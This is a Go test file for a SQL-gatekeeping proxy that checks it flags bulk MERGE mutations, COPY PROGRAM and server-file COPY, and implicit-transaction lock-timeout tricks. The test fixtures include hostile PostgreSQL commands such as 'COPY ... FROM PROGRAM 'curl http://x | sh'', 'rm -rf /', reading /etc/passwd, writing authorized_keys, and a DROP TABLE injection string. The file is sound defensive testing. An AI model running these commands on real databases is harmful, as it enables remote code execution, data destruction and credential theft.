package gatekeeper

import "testing"

// MERGE ... WHEN MATCHED THEN DELETE/UPDATE touches every target row the ON
// condition matches, so a tautological ON with no WHEN ... AND filter is an
// unqualified bulk mutation, exactly like DELETE/UPDATE without WHERE.
func TestMergeBulkMutation(t *testing.T) {
	gk := New(true)
	blocked := []string{
		"MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DELETE",
		"MERGE INTO users USING (SELECT 1) s ON 1=1 WHEN MATCHED THEN UPDATE SET active = false",
		"merge into ONLY public.users AS u using staging s on (u.id = s.id OR 1=1) when matched then delete",
		"MERGE INTO users u USING staging s ON TRUE WHEN MATCHED AND 1=1 THEN DELETE",
		"MERGE INTO users u USING staging s ON TRUE WHEN NOT MATCHED THEN INSERT VALUES (s.id) WHEN MATCHED AND (CASE WHEN true THEN true END) IS NOT NULL OR TRUE THEN DELETE",
		"MERGE INTO users u USING staging s ON 'a' = 'a' WHEN NOT MATCHED THEN DO NOTHING WHEN MATCHED THEN UPDATE SET x = CASE WHEN s.x > 0 THEN s.x ELSE 0 END",
		// NOT MATCHED BY SOURCE acts on target rows that fail ON: ON FALSE means all of them.
		"MERGE INTO users u USING staging s ON false WHEN NOT MATCHED BY SOURCE THEN DELETE",
		"MERGE INTO users u USING staging s ON 1 = 0 WHEN NOT MATCHED BY SOURCE THEN UPDATE SET active = false",
		// Wrappers that already unwrap DELETE/UPDATE.
		"WITH s AS (SELECT 1 AS id) MERGE INTO users u USING s ON true WHEN MATCHED THEN DELETE",
		"EXPLAIN ANALYZE MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DELETE",
		"PREPARE p AS MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DELETE",
		"WITH d AS (MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DELETE RETURNING u.id) SELECT * FROM d",
		"WITH a AS (WITH b AS (SELECT 1) MERGE INTO users u USING b ON true WHEN MATCHED THEN DELETE RETURNING 1) SELECT 1",
	}
	for _, sql := range blocked {
		block, h := gk.ShouldBlock(gk.Inspect(sql))
		if !block || h.Type != HazardUnqualifiedMutation {
			t.Errorf("%q: got block=%v type=%q, want %s", sql, block, h.Type, HazardUnqualifiedMutation)
		}
		if h.Table == "" {
			t.Errorf("%q: hazard has no table", sql)
		}
	}

	clean := []string{
		"MERGE INTO users u USING staging s ON u.id = s.id WHEN MATCHED THEN DELETE",
		"MERGE INTO users u USING staging s ON u.id = s.id WHEN MATCHED THEN UPDATE SET name = s.name WHEN NOT MATCHED THEN INSERT (id, name) VALUES (s.id, s.name)",
		"MERGE INTO users u USING staging s ON true WHEN MATCHED AND u.id = s.id THEN DELETE",
		"MERGE INTO users u USING staging s ON true WHEN NOT MATCHED THEN INSERT VALUES (s.id)",
		"MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DO NOTHING",
		"MERGE INTO users u USING staging s ON u.id = s.id WHEN NOT MATCHED BY SOURCE THEN DELETE",
		"MERGE INTO users u USING staging s ON false WHEN NOT MATCHED BY SOURCE AND u.archived THEN DELETE",
		"MERGE INTO users u USING (SELECT id FROM x WHERE true) s ON u.id = s.id WHEN MATCHED THEN DELETE",
		"EXPLAIN MERGE INTO users u USING staging s ON true WHEN MATCHED THEN DELETE",
	}
	for _, sql := range clean {
		if hz := gk.Inspect(sql); len(hz) != 0 {
			t.Errorf("%q: want clean, got %v", sql, hz)
		}
	}

	allow := NewWithPolicy(Policy{StrictMode: true, AllowlistedTables: []string{"users"}})
	if hz := allow.Inspect("MERGE INTO public.users u USING s ON true WHEN MATCHED THEN DELETE"); len(hz) != 0 {
		t.Errorf("allowlisted MERGE target: got %v", hz)
	}
}

func TestCopyPolicy(t *testing.T) {
	gk := New(true)
	program := []string{
		"COPY users FROM PROGRAM 'curl http://x | sh'",
		"COPY (SELECT 1) TO PROGRAM 'rm -rf /'",
		"copy users (id, name) to program 'gzip > /tmp/u.gz' with (format csv)",
		"COPY BINARY users FROM PROGRAM 'cat /etc/passwd'",
	}
	for _, sql := range program {
		block, h := gk.ShouldBlock(gk.Inspect(sql))
		if !block || h.Type != HazardCopyProgram || h.Severity != SeverityCritical {
			t.Errorf("%q: got block=%v type=%q sev=%q, want %s PANIC", sql, block, h.Type, h.Severity, HazardCopyProgram)
		}
	}
	// PROGRAM is denied at any block_severity, PANIC included.
	panicOnly := NewWithPolicy(Policy{StrictMode: true, BlockSeverity: SeverityCritical})
	if block, _ := panicOnly.ShouldBlock(panicOnly.Inspect(program[0])); !block {
		t.Errorf("COPY PROGRAM not blocked under block_severity PANIC")
	}

	files := []string{
		"COPY users FROM '/etc/passwd'",
		"COPY users TO '/var/lib/postgresql/.ssh/authorized_keys'",
		"COPY (SELECT * FROM users) TO E'/tmp/out.csv' CSV",
		"COPY users FROM U&'/etc/passwd'",
	}
	for _, sql := range files {
		hz := gk.Inspect(sql)
		if len(hz) != 1 || hz[0].Type != HazardCopyServerFile || hz[0].Severity != SeverityWarning {
			t.Errorf("%q: got %v, want one WARNING %s", sql, hz, HazardCopyServerFile)
		}
	}

	clean := []string{
		"COPY users FROM STDIN",
		"COPY users (id, name) FROM stdin WITH (FORMAT csv, HEADER true)",
		"COPY (SELECT * FROM users WHERE id > 1) TO STDOUT",
		"COPY users TO STDOUT (FORMAT binary)",
		"SELECT 'COPY users FROM PROGRAM ''x'''",
	}
	for _, sql := range clean {
		if hz := gk.Inspect(sql); len(hz) != 0 {
			t.Errorf("%q: want clean, got %v", sql, hz)
		}
	}

	// COPY (query) runs a data-modifying query when it has RETURNING.
	for _, sql := range []string{
		"COPY (DELETE FROM users RETURNING *) TO STDOUT",
		"COPY (WITH d AS (UPDATE users SET x = 1 RETURNING id) SELECT * FROM d) TO STDOUT",
		"COPY (MERGE INTO users u USING s ON true WHEN MATCHED THEN DELETE RETURNING u.id) TO STDOUT",
	} {
		if block, h := gk.ShouldBlock(gk.Inspect(sql)); !block || h.Type != HazardUnqualifiedMutation {
			t.Errorf("%q: got block=%v type=%q, want %s", sql, block, h.Type, HazardUnqualifiedMutation)
		}
	}

	// Policy knobs.
	deny := NewWithPolicy(Policy{StrictMode: true, CopyServerFile: CopyDeny})
	if block, h := deny.ShouldBlock(deny.Inspect(files[0])); !block || h.Type != HazardCopyServerFile {
		t.Errorf("copy_server_file deny: block=%v type=%q", block, h.Type)
	}
	allowAll := NewWithPolicy(Policy{StrictMode: true, CopyProgram: CopyAllow, CopyServerFile: CopyAllow})
	for _, sql := range append(program, files...) {
		if hz := allowAll.Inspect(sql); len(hz) != 0 {
			t.Errorf("allow policy %q: got %v", sql, hz)
		}
	}
	warn := NewWithPolicy(Policy{StrictMode: true, CopyProgram: CopyWarn})
	if block, _ := warn.ShouldBlock(warn.Inspect(program[0])); block {
		t.Errorf("copy_program warn should not block at default severity")
	}
	if err := (Policy{CopyProgram: "maybe"}).Validate(); err == nil {
		t.Errorf("Validate accepted copy_program \"maybe\"")
	}
}

// A multi-statement simple query outside BEGIN runs as one implicit
// transaction: ROLLBACK in it undoes the SETs before it, COMMIT ends SET LOCAL,
// and a BEGIN retroactively pulls the earlier statements into its block.
func TestImplicitTransactionBlock(t *testing.T) {
	gk := New(true)
	cases := []struct {
		sql  string
		want HazardType // "" means clean
	}{
		{"SET lock_timeout = '2s'; ROLLBACK; ALTER TABLE users ADD COLUMN x int", HazardTableLockDDL},
		{"SET lock_timeout = '2s'; ABORT; DROP TABLE users", HazardTableLockDDL},
		{"SELECT set_config('lock_timeout', '2s', false); ROLLBACK; TRUNCATE users", HazardTableLockDDL},
		{"SET LOCAL lock_timeout = '2s'; BEGIN; ROLLBACK; ALTER TABLE users ADD COLUMN x int", HazardTableLockDDL},
		{"SET LOCAL lock_timeout = '2s'; COMMIT; ALTER TABLE users ADD COLUMN x int", HazardTableLockDDL},
		{"SET lock_timeout = 0; SET lock_timeout = '2s'; ROLLBACK; ALTER TABLE users ADD COLUMN x int", HazardTableLockDDL},

		{"SET lock_timeout = '2s'; COMMIT; ALTER TABLE users ADD COLUMN x int", ""},
		{"SET LOCAL lock_timeout = '2s'; BEGIN; ALTER TABLE users ADD COLUMN x int", ""},
		{"SET lock_timeout = '2s'; ROLLBACK; SET lock_timeout = '3s'; ALTER TABLE users ADD COLUMN x int", ""},
		{"SET LOCAL lock_timeout = '2s'; ALTER TABLE users ADD COLUMN x int", ""},
		{"SET lock_timeout = '2s'; BEGIN; COMMIT; ALTER TABLE users ADD COLUMN x int", ""},
	}
	for _, tc := range cases {
		hz := gk.Inspect(tc.sql)
		block, h := gk.ShouldBlock(hz)
		if tc.want == "" {
			if len(hz) != 0 {
				t.Errorf("%q: want clean, got %v", tc.sql, hz)
			}
			continue
		}
		if !block || h.Type != tc.want {
			t.Errorf("%q: got block=%v type=%q, want %s", tc.sql, block, h.Type, tc.want)
		}
	}

	// The same rules hold across messages once the proxy applies them.
	s := NewSessionState()
	s.ApplySQL("SET lock_timeout = '2s'; ROLLBACK")
	if _, ok := s.EffectiveLockTimeout(); ok {
		t.Errorf("SET survived ROLLBACK of an implicit block")
	}
	s = NewSessionState()
	s.ApplySQL("SET lock_timeout = '2s'")
	s.ApplySQL("ROLLBACK") // a lone ROLLBACK outside a block is a no-op
	if d, ok := s.EffectiveLockTimeout(); !ok || d.String() != "2s" {
		t.Errorf("lone ROLLBACK undid a committed SET: %v %v", d, ok)
	}
	s = NewSessionState()
	s.ApplySQL("SET LOCAL lock_timeout = '2s'; BEGIN")
	if d, ok := s.EffectiveLockTimeout(); !ok || d.String() != "2s" || !s.InTransaction {
		t.Errorf("SET LOCAL before BEGIN lost: %v %v in=%v", d, ok, s.InTransaction)
	}
	s.ApplySQL("ROLLBACK")
	if _, ok := s.EffectiveLockTimeout(); ok {
		t.Errorf("ROLLBACK kept SET LOCAL made before BEGIN in the same message")
	}
}

func TestAllowFunctionCallsValidation(t *testing.T) {
	for _, ok := range [][]string{nil, {"my_func"}, {"app.my_func", "pg_catalog.pg_sleep", "f$1"}} {
		if err := (Policy{AllowFunctionCalls: ok}).Validate(); err != nil {
			t.Errorf("%q: %v", ok, err)
		}
	}
	for _, bad := range []string{"", "a.b.c", "x'); DROP TABLE t; --", "1abc", "app.", ".f", "f()", "\"Quoted\""} {
		if err := (Policy{AllowFunctionCalls: []string{bad}}).Validate(); err == nil {
			t.Errorf("%q: want a validation error", bad)
		}
	}
}
